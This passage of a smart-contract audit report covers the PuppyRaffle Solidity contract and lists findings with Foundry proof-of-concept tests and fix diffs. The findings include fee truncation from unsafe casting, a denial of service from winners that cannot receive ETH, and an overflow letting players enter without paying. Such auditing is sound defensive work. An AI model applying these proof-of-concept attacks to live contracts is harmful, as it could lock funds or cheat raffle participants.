-            for (uint256 j = i + 1; j < players.length; j++) {
-                require(players[i] != players[j], "PuppyRaffle: Duplicate player");
-            }
-        }
        emit RaffleEnter(newPlayers);
    }
.
.
.
    function selectWinner() external {
+       raffleId = raffleId + 1;
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over"); 
        }
```

</details><br>

3. Alternatively, you could use [OpenZeppelin's EnumerableSet](https://docs.openzeppelin.com/contracts/5.x/api/utils#EnumerableSet) library.

### [M-2] Unsafe casting risk in `PuppyRaffle::totalFees` can cause losing fees

**Location:** `PuppyRaffle.sol: 134`

**Description:** In the `PuppyRaffle::selectWinner` function, the calculation of `PuppyRaffle::totalFees` involves an unsafe typecast from `uint256` to `uint64`. If the `uint256` value being cast exceeds the maximum value of `uint64`, a truncation occurs and an overflow happens. In Foundry chisel we can observe the following:

```javascript
    uint64 myVar = type(uint64).max
    // 18446744073709551615
    myVar = myVar + 1
    // myVar will be 0
```

**Impact:** If the total collected fees in a raffle exceed approximately 18 ETH, the value will surpass `type(uint64).max`, causing an overflow and resulting in value truncation. This would permanently lock a portion of the fees in the contract.

**Proof of Concept:**

When 100 players join a raffle, the calculated `PuppyRaffle::totalFees` is lower than the expected value due to unsafe casting:

<details> <summary>Unsafe Typecasting</summary>

```javascript
    function testTotalFeesUnsafeCasting() public {
        uint256 playersNum = 100;
        address[] memory players = new address[](playersNum);
        for (uint256 i = 0; i < playersNum; i++) {
            players[i] = address(i);
        }

        puppyRaffle.enterRaffle{value: entranceFee * playersNum}(players);
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        puppyRaffle.selectWinner();

        uint256 expectedTotalFees = ((entranceFee * playersNum) * 20) / 100;
        console.log("Expected Total Fees: ", expectedTotalFees);
        uint256 actualTotalFees = puppyRaffle.totalFees();
        console.log("Actual Total Fees: ", actualTotalFees);

        assert(actualTotalFees < expectedTotalFees);
    }
```

</details><br>

**Recommended Mitigation:** Declare `PuppyRaffle::totalFees` as a `uint256` instead of a `uint64`, and remove the typecasting. The minor potential gas optimization mentioned in the comments should not be prioritized over preventing a serious vulnerability.

```diff
-   uint64 public totalFees = 0;
+   uint256 public totalFees = 0;
.
.
.
-   totalFees = totalFees + uint64(fee);
+   totalFees = totalFees + fee;
```

### [M-3] Smart contract wallet or malicious winners without `fallback` and `receive` functions block the start of a new raffle

**Location:** `PuppyRaffle.sol: 151`

**Description:** If a smart contract without a `fallback` or `receive` function participates in the raffle and is selected as the winner, the protocol cannot transfer the prize to that address. In this state, the raffle cannot be finalized; `PuppyRaffle::selectWinner` will keep being called until an address that can accept ETH is chosen as the winner, disrupting the normal operation of the protocol.

**Impact:** The protocol’s flow —finalizing one raffle and starting the next— is disrupted. Finalizing a raffle may require multiple calls to `PuppyRaffle::selectWinner`, causing unnecessary gas wasting. Moreover, the rightful winner cannot be paid, and the prize may end up being awarded to a different address.

**Proof of Concept:**
In the example below, four contracts without `fallback/receive` functions enter the raffle. When `PuppyRaffle::selectWinner` is called, the transfer fails because the selected winner cannot accept ETH, preventing the raffle from being finalized.

<details> <summary>Reverting Winner</summary>

The test scenario of this problem:

```javascript
    function testRevertingWinner() public {
        uint256 playersNum = 4;
        address[] memory players = new address[](playersNum);

        for (uint256 i; i < playersNum; i++) {
            RevertingWinner entrant = new RevertingWinner(i);
            players[i] = address(entrant);
        }

        puppyRaffle.enterRaffle{value: entranceFee * playersNum}(players);
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        vm.expectRevert("PuppyRaffle: Failed to send prize pool to winner");
        puppyRaffle.selectWinner();
    }
```

And the entrant contracts who will revert the raffle prize:

```javascript
    contract RevertingWinner {
        uint256 contractId;

        constructor(uint256 _contractId) {
            contractId = _contractId;
        }
    }
```

</details><br>

**Recommended Mitigation:** 
1. Preventing smart contracts from entering the raffle is an option but not recommended, as it would also exclude smart-contract wallets and multi-sig wallets.
2. Adopt a pull-payment model (“pull over push”). Maintain a mapping from `winner address -> payout` amount and let winners claim their rewards via a `claimPrize` function. This improves robustness and security by avoiding forced ETH transfers.


## Low 

### [L-1] `PuppyRaffle::getActivePlayerIndex` function returns 0 for nonexistent players and the player at 0 index, causing confusion to 0th entrant

**Location:** `PuppyRaffle.sol: 110`

**Description:** A player at 0th index of `PuppyRaffle::players` array, this function returns 0; and also returns 0 if an address is not in that array according to natspec.

**Impact:** The first entrant may think that they did not enter the raffle. So, they can attempt to enter the raffle one more time, causing waste of gas due to address duplication error.

**Proof of Concept:**

1. Player enter the raffle as the first entrant.
2. Player check their index by calling `PuppyRaffle::getActivePlayerIndex`.
3. The function returns 0, because player is at 0th index.
4. Player thinks they are not in the raffle and tries to reenter.

    <details>
    <summary>Players Index Confusion</summary>

    ```javascript
        function testIndexConfusion() public playerEntered {
            uint256 entrantIndex = puppyRaffle.getActivePlayerIndex(playerOne);
            uint256 nonexistentEntrantIndex = puppyRaffle.getActivePlayerIndex(makeAddr("nonexistent"));

            assert(entrantIndex == nonexistentEntrantIndex);

            address[] memory players = new address[](1);
            players[0] = playerOne;

            vm.deal(playerOne, 1 ether);

            vm.expectRevert("PuppyRaffle: Duplicate player");
            vm.prank(playerOne);
            puppyRaffle.enterRaffle{value: entranceFee}(players);
        }
    ```
    </details><br>

**Recommended Mitigation:** The easiest solution is throwing a revert instead of returning 0. Another and more complex solution is reserving 0th index of array for nonexistents in any raffle. But the best solution is returning a value such as `-1(int256)` for nonexistents.

```diff
-   function getActivePlayerIndex(address player) external view returns (uint256) {
+   function getActivePlayerIndex(address player) external view returns (int256) {
        for (uint256 i = 0; i < players.length; i++) {
            if (players[i] == player) {
                return i;
            }
        }
-       return 0;
+       return -1;
    }
```

### [L-2] NFT rarity probabilities are miscomputed, potentially misleading users

**Location:** `PuppyRaffle.sol: 140-146`

**Description:** Rarity weights are defined as 70/25/5 for COMMON/RARE/LEGENDARY:

```javascript
    uint256 public constant COMMON_RARITY = 70;
    uint256 public constant RARE_RARITY = 25;
    uint256 public constant LEGENDARY_RARITY = 5;
```
However, in `PuppyRaffle::selectWinner` a uniform rarity in [0, 99] is drawn and the thresholds use `<=`. This yields:

- COMMON: 0..70 → 71 outcomes (should be 70),
- RARE: 71..95 → 25 outcomes (correct),
- LEGENDARY: 96..99 → 4 outcomes (should be 5).

**Impact:** The effective distribution deviates from the advertised 70/25/5 split (COMMON =71%, LEGENDARY =4%), creating a mismatch between user expectations and on-chain outcomes.

**Proof of Concept:**

```javascript
    uint256 public constant COMMON_RARITY = 70;
    uint256 public constant RARE_RARITY = 25;
    uint256 public constant LEGENDARY_RARITY = 5;
    .
    .
    .
    uint256 rarity = uint256(keccak256(abi.encodePacked(msg.sender, block.difficulty))) % 100;
    // (rarity <= 70) ---> includes from 0 to 70, has 71 number unit. But expected 70!
    if (rarity <= COMMON_RARITY) {
        tokenIdToRarity[tokenId] = COMMON_RARITY;
    // (rarity <= 70 + 25) ---> includes from 71 to 95, has 25 number unit. As expected.
    } else if (rarity <= COMMON_RARITY + RARE_RARITY) {
        tokenIdToRarity[tokenId] = RARE_RARITY;
    // (95 > rarity) ---> includes from 96 to 99 (max value), has 4 number unit. But expected 5!
    } else {
        tokenIdToRarity[tokenId] = LEGENDARY_RARITY;
    }
```

**Recommended Mitigation:** Use strict `<` with cumulative thresholds so the buckets are 0..69, 70..94, 95..99 (70/25/5 exactly).

```diff
    uint256 rarity = uint256(keccak256(abi.encodePacked(msg.sender, block.difficulty))) % 100;
-   if (rarity <= COMMON_RARITY) {
+   if (rarity < COMMON_RARITY) {
        tokenIdToRarity[tokenId] = COMMON_RARITY;
-   } else if (rarity <= COMMON_RARITY + RARE_RARITY) {
+   } else if (rarity < COMMON_RARITY + RARE_RARITY) {
        tokenIdToRarity[tokenId] = RARE_RARITY;
    } else {
        tokenIdToRarity[tokenId] = LEGENDARY_RARITY;
    }
```

An alternative approach: keep `<=` but sample `rarity = (rand % 100) + 1` and compare to thresholds in [1..100] (e.g., <= 70, <= 95, else).

### [L-3] Time-boundary check in selectWinner overlaps with final entry moment

**Location:** `PuppyRaffle.sol: 126`

**Description:** Because this check is inclusive (>=), the function can be called exactly at `raffleStartTime + raffleDuration`. If entries are allowed up to and including the deadline (a common UX expectation), this creates an overlap where both a last-moment entry and settlement are valid at the same timestamp.

**Impact:** Race/ambiguity at the cutoff; the raffle may be settled at the exact deadline before final entrants are processed, leading to unfair outcomes.

**Proof of Code:** We can invoke `PuppyRaffle::selectWinner` while the raffle is still open. As the snippet below shows, the inclusive time check lets it run exactly at `raffleStartTime + raffleDuration`, the same timestamp at which a last-minute participant can still enter.

<details>
<summary>Selecting winner in raffle duration</summary>

```javascript
    function testAmbigousSelectWinnerTime() public playersEntered {
        address[] memory players = new address[](1);
        address lastMinutePlayer = makeAddr("lastMinute");
        players[0] = lastMinutePlayer;
        vm.deal(lastMinutePlayer, 1 ether);

        vm.warp(block.timestamp + duration);
        vm.roll(block.number + 1);

        uint256 previousTotalSupply = puppyRaffle.totalSupply();

        puppyRaffle.enterRaffle{value: entranceFee}(players);

        puppyRaffle.selectWinner();

        uint256 currentTotalSupply = puppyRaffle.totalSupply();

        assert(previousTotalSupply + 1 == currentTotalSupply);
    }
```

</details><br>

**Recommneded Mitigation:** Make the settlement window strictly after the deadline:

```diff
-   require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
+   require(block.timestamp > raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
```

### [L-4] Fee multiplication can overflow, enabling underpayment or free entries

**Location:** `PuppyRaffle.sol: 80`

Description: The total cost for a batched entry is computed as `entranceFee * players.length`. If this product exceeds `type(uint256).max`, it overflows (under Solidity <0.8.0 or inside any unchecked block), wrapping to a much smaller value. If the contract then checks `msg.value == entranceFee * players.length`, an attacker can pay only the wrapped amount—potentially near zero—to enter.

**Impact:** Economic loss and broken accounting invariants. Attackers can get entries at a fraction of the intended cost (or free), skewing the raffle and depriving the prize pool/fee vault of expected funds.

**Proof of Concept:** Although this attack is very unlikely to occur, an example scenario with an extremely high entrance fee is given below.

<details>
<summary>Entrance fee calculation overflow</summary>

```javascript
    function testCanEnterManyAndPayLess() public {
        uint256 entranceFee = type(uint256).max / 2 + 1; // half of max value
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );

        address[] memory players = new address[](2); // enter two players
        players[0] = playerOne;
        players[1] = playerTwo;

        puppyRaffle.enterRaffle{value: 0}(players); // user pays no fee
    }
 ```

</details><br>

**Recommended Mitigation:**
- Upgrade compiler to a recent Solidity with built-in checked arithmetic and avoid unchecked around fee math.
- If supporting older compilers is unavoidable, use [Openzeppelin's SafeMath](https://docs.openzeppelin.com/contracts/2.x/api/math#SafeMath) library for all fee-related arithmetic.


### [L-5] `PuppyRaffle::entranceFee` lacks a minimum bound; integer division can zero out prize pool/fees

**Location:** `PuppyRaffle.sol 132-133`

Description: The totals are computed with integer division. If `totalAmountCollected * 80` below 100, `PuppyRaffle::prizePool` becomes 0 due to loss of precision. With very small `PuppyRaffle::entranceFee` (or few players), prizePool and/or totalFees can round to zero despite non-zero deposits.

**Impact:** Rare but possible misconfiguration leading to a zero prize pool or zero fees, confusing users, harming UX, and creating minor fund-distribution inaccuracies.

**Proof of Concept:** Although this bug is very unlikely to occur, an example scenario with an extremely low entrance fee is given below.

<details> <summary>Zero prize pool due to tiny entrance fee</summary>

```javascript
    function testPrizePoolRoundsToZeroWhenFeeTooSmall() public {
        // Arrange: entranceFee so small that 80% rounds down to zero
        uint256 lowEntranceFee = 1 wei;
        puppyRaffle = new PuppyRaffle(lowEntranceFee, feeAddress, duration);

        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: lowEntranceFee * 4}(players);

        // Fast-forward to end and settle
        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);
        puppyRaffle.selectWinner();

        // Integer division: (1 * 80) / 100 == 0
        // Prize pool and fees round to zero; funds remain stuck in the contract.
        assert(puppyRaffle.totalFees() == 0);
        assertEq(address(puppyRaffle).balance, 1); // 1 wei still held
    }
```

</details><br>

**Recommended Mitigation:** Enforce a sensible minimum fee at deployment/update:

```javascript
    uint256 public immutable MIN_ENTRANCE_FEE = /* e.g., 1e14 wei */;
    .
    .
    .
    constructor(uint256 entranceFee_) {
        require(entranceFee_ >= MIN_ENTRANCE_FEE, "Fee too low");
        i_entranceFee = entranceFee_;
    }
```

## Informational

### [I-1] Solidity pragma should be specific and current version, not wide and old version

**Location:** `PuppyRaffle.sol: 2`

**Description:** Consider using a specific version of Solidity in your contracts instead of a wide version. For example, instead of `pragma solidity ^0.8.0;`, use `pragma solidity 0.8.0;`.<br>
Also It should be a current stable version, not an outdated version. For example, isntead of `pragma solidity 0.8.7;`, use `pragma solidity 0.8.30;`.

**Recommended Mitigation:**

```diff
-	pragma solidity ^0.7.6;
+   pragma solidity 0.8.30;
```

### [I-2] Missing checks for `address(0)` when assigning values to address state variables

**Location:** `PuppyRaffle.sol: 62, 168`

**Description:** Check for `address(0)` when assigning values to address state variables. Since the owner can change the `PuppyRaffle::feeAddress` in any time, zero address check can be redundant control.

### [I-3] `PuppyRaffle::selectWinner` does not follow CEI, which is best practice

**Location:** `PuppyRaffle.sol: 151-153`

**Description:** For implementing best practices and writing clean code, CEI (Checks, Effects, Interactions) pattern should be followed in functions.

```diff
-       (bool success,) = winner.call{value: prizePool}("");
-       require(success, "PuppyRaffle: Failed to send prize pool to winner");
        _safeMint(winner, tokenId);
+       (bool success,) = winner.call{value: prizePool}("");
+       require(success, "PuppyRaffle: Failed to send prize pool to winner");
```

### [I-4] `PuppyRaffle::selectWinner` should use `_mint` instead of `_safeMint` for avoiding potential reentrancy risks

**Location:** `PuppyRaffle.sol: 154`

**Description:** The `_safeMint` function in Openzeppelin's ERC721 implementation is essentially a check designed to prevent the NFT recipient from being stucked within the NFT itself when they receive it, if it's a contract. It does this by checking for the recipient's `onERC721Received` function, and thus calling it. In other words, the `_safeMint` function actually has an external call. Therefore, while the `PuppyRaffle::selectWinner` function doesn't pose a classic reentrancy risk, it can always open the door to other reentrancy scenarios. Consequently, using the classic `_mint` function instead of the `_safeMint` function is a better practice. See more about `_safeMint`'s attack scenario with the PoC: [safeMint's Reentrancy Risk](https://www.calibersec.com/understanding-and-exploiting-reentrancy-while-safemint-ing-nfts/)


### [I-5] Using magic numbers are not recommended for code readiness

**Location:** `PuppyRaffle.sol: 132, 133`

**Description:** If the same constant literal value is used multiple times, create a constant state variable and reference it throughout the contract.

   ```javascript
        uint256 public constant PRIZE_POOL_PERCENTAGE = 80;
        uint256 public constant FEE_PERCENTAGE = 20;
        uint256 public constant POOL_PRECISION = 100;
        
        uint256 prizePool = (totalAmountCollected * PRIZE_POOL_PERCENTAGE) / POOL_PRECISION;
        uint256 fee = (totalAmountCollected * FEE_PERCENTAGE) / POOL_PRECISION;
   ```

### [I-6] Events should be emitted for state changes

**Location:** `PuppyRaffle.sol: 125, 157`

**Description:** Emitting events in functions that modify contract state is important for frontend integration and for enabling off-chain systems to track state transitions. The functions `PuppyRaffle::selectWinner` and `PuppyRaffle::withdrawFees` change state but do not emit any events. Updates to variables such as `PuppyRaffle::totalFees`, `PuppyRaffle::raffleStartTime`, and `PuppyRaffle::previousWinner` should be reflected in emitted events.

### [I-7] Unused code block should be removed

**Location:** `PuppyRaffle.sol: 173-180`

**Description:** There is a dead code in the contract, which is not used. Unused codes should be removed for code readiness and gas optimization.

```diff
-    function _isActivePlayer() internal view returns (bool) {
-        for (uint256 i = 0; i < players.length; i++) {
-            if (players[i] == msg.sender) {
-                return true;
-            }
-        }
-        return false;
-    }
```

### [I-8] A consistent naming standard for storage and immutable variables should be followed

**Location:** `PuppyRaffle.sol: 21-30, 38-50`

**Description:** To clearly distinguish variable categories, prefix state variables stored in contract storage with `s_`, and prefix immutable variables with `i_`. This convention improves readability and reduces mistakes during reviews by making mutability and storage semantics explicit. A few examples:

```diff
-   uint256 public immutable entranceFee;
+   uint256 public immutable i_entranceFee;
-   address[] public players;
+   address[] public s_players;
-   address public previousWinner;
+   address public s_previousWinner;
```

### [I-9] A struct-based, single-source rarity configuration over parallel mappings should be preferred

**Location:** `PuppyRaffle.sol: 34-35`

**Description:** Using parallel mappings to hold rarity metadata (e.g., probabilities, names, URIs) increases cognitive load and risks drift between keys. A single, well-typed configuration —enum + struct stored in an array— keeps related fields together, preserves ordering, and simplifies iteration and validation (e.g., checking that probabilities sum to 100).

```javascript
    enum Rarity { COMMON, RARE, LEGENDARY }
    struct RarityInfo {
        uint256 probability; // %70, %25, %5
        string name;
        string uri;
    }

    RarityInfo[] public rarities;

    constructor(...) {
            rarities.push(RarityInfo(70, "common", commonImageUri));
            rarities.push(RarityInfo(25, "rare", rareImageUri));
            rarities.push(RarityInfo(5, "legendary", legendaryImageUri));
        }
```

### [I-10] Missing check for empty players array

**Location:** `PuppyRaffle.sol: 80`

**Description:** The function proceeds even when `players.length == 0`, resulting in a “raffle entered" event with no participants and inconsistent state. Add explicit non-zero check:

```diff
+   require(newPlayers.length > 0, "No participants");
    require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
    for (uint256 i = 0; i < newPlayers.length; i++) {
        players.push(newPlayers[i]);
    }
```

### [I-11] Index frequently queried event fields for more effective log filtering

**Location:** `PuppyRaffle.sol: 53-55`

**Description:** The events currently do not mark searchable fields as indexed. Adding `indexed` (up to three parameters per event) enables efficient off-chain filtering by explorers, subgraphs, and monitoring tools.

```diff
-   event RaffleEnter(address[] newPlayers);
+   event RaffleEnter(address[] indexed newPlayers);
-   event RaffleRefunded(address player);
+   event RaffleRefunded(address indexed player);
-   event FeeAddressChanged(address newFeeAddress);
+   event FeeAddressChanged(address indexed newFeeAddress);
```

### [I-12] Add liveness for winner selection via Chainlink Automation

**Location:** `PuppyRaffle.sol: 125`

**Description:** Currently, `PuppyRaffle::selectWinner` relies on someone calling it. If no one does, a raffle can remain in a finished-but-unsettled state indefinitely. While this isn’t a direct security issue, it harms UX (stuck raffles, locked rewards) and increases operational burden for developers. Use [Chainlink Automation](https://docs.chain.link/chainlink-automation) (formerly Keepers) to programmatically trigger winner selection once eligibility conditions are met. Implement `checkUpkeep` to verify when the raffle is ready (e.g., time elapsed, minimum active players met, state is OPEN, prize pool > 0), and `performUpkeep` to call `PuppyRaffle::selectWinner`. Include a guard so `performUpkeep` reverts when conditions are not met to prevent spurious calls.

### [I-13] Insufficient test coverage; raise to => 90% for reliability and maintainability

**Description:** The current test suite does not provide sufficient coverage. Critical paths (accounting, refund/selection flows, access control, and failure modes) are under-tested. This reduces confidence in refactors and increases the chance of undiscovered bugs reaching production. Current test coverage: <br>
╭------------------------------+----------------+----------------+----------------+---------------╮
| File                         | % Lines        | % Statements   | % Branches     | % Funcs       |
+=================================================================================================+
| script/DeployPuppyRaffle.sol | 0.00% (0/4)    | 0.00% (0/4)    | 100.00% (0/0)  | 0.00% (0/1)   |
|------------------------------+----------------+----------------+----------------+---------------|
| src/PuppyRaffle.sol          | 84.21% (64/76) | 84.88% (73/86) | 69.23% (18/26) | 80.00% (8/10) |
|------------------------------+----------------+----------------+----------------+---------------|
| Total                        | 80.00% (64/80) | 81.11% (73/90) | 69.23% (18/26) | 72.73% (8/11) |
╰------------------------------+----------------+----------------+----------------+---------------╯


## Gas 

### [G-1] Unchanged variables should be marked as `immutable` or `constant`

**Location:** `PuppyRaffle.sol: 24, 38, 43, 48`

**Description:** Marking `constant` or `immutable` unchanged variables decreases gas cost during the contract initialization.

**Recommended Mitigation:**

- `PuppyRaffle:raffleDuration` should be marked as `immutable`.
- `PuppyRaffle:commonImageUri` should be marked as `constant`.
- `PuppyRaffle:rareImageUri` should be marked as `constant`.
- `PuppyRaffle:legendaryImageUri` should be marked as `constant`.


### [G-2] Storage variables in a loop should be cached

**Location:** `PuppyRaffle.sol: 86-87`

**Description:** Everytime you call `players.length` you read from storage, as opposed to memory which is more gas efficient.<br><br>

**Recommended Mitigation:**

```diff
+ uint256 playersLength = players.length;
- for (uint256 i = 0; i < players.length - 1; i++) {
+ for (uint256 i = 0; i < playersLength - 1; i++) {
-    for (uint256 j = i + 1; j < players.length; j++) {
+    for (uint256 j = i + 1; j < playersLength; j++) {
      require(players[i] != players[j], "PuppyRaffle: Duplicate player");
    }
}
```

### [G-3] Prefer external over public for externally called-only functions

**Location:** `PuppyRaffle.sol: 79, 96`

**Description:** `PuppyRaffle::enterRaffle` and `PuppyRaffle::refund` are not called from within the contract. Such functions can be marked external instead of public to tighten the surface area and reduce gas cost.

```diff
-   function enterRaffle(address[] memory newPlayers) public payable {
+   function enterRaffle(address[] memory newPlayers) external payable {

-   function refund(uint256 playerIndex) public {
+   function refund(uint256 playerIndex) external {
```

### [G-4] Redundant assignment to default value wastes gas

Location: `PuppyRaffle.sol: 30`

Description: Re-assigning a variable to 0 at initialization is unnecessary because Solidity zero-initializes storage and memory by default.

```diff
-   uint64 public totalFees = 0;
+   uint64 public totalFees;
```
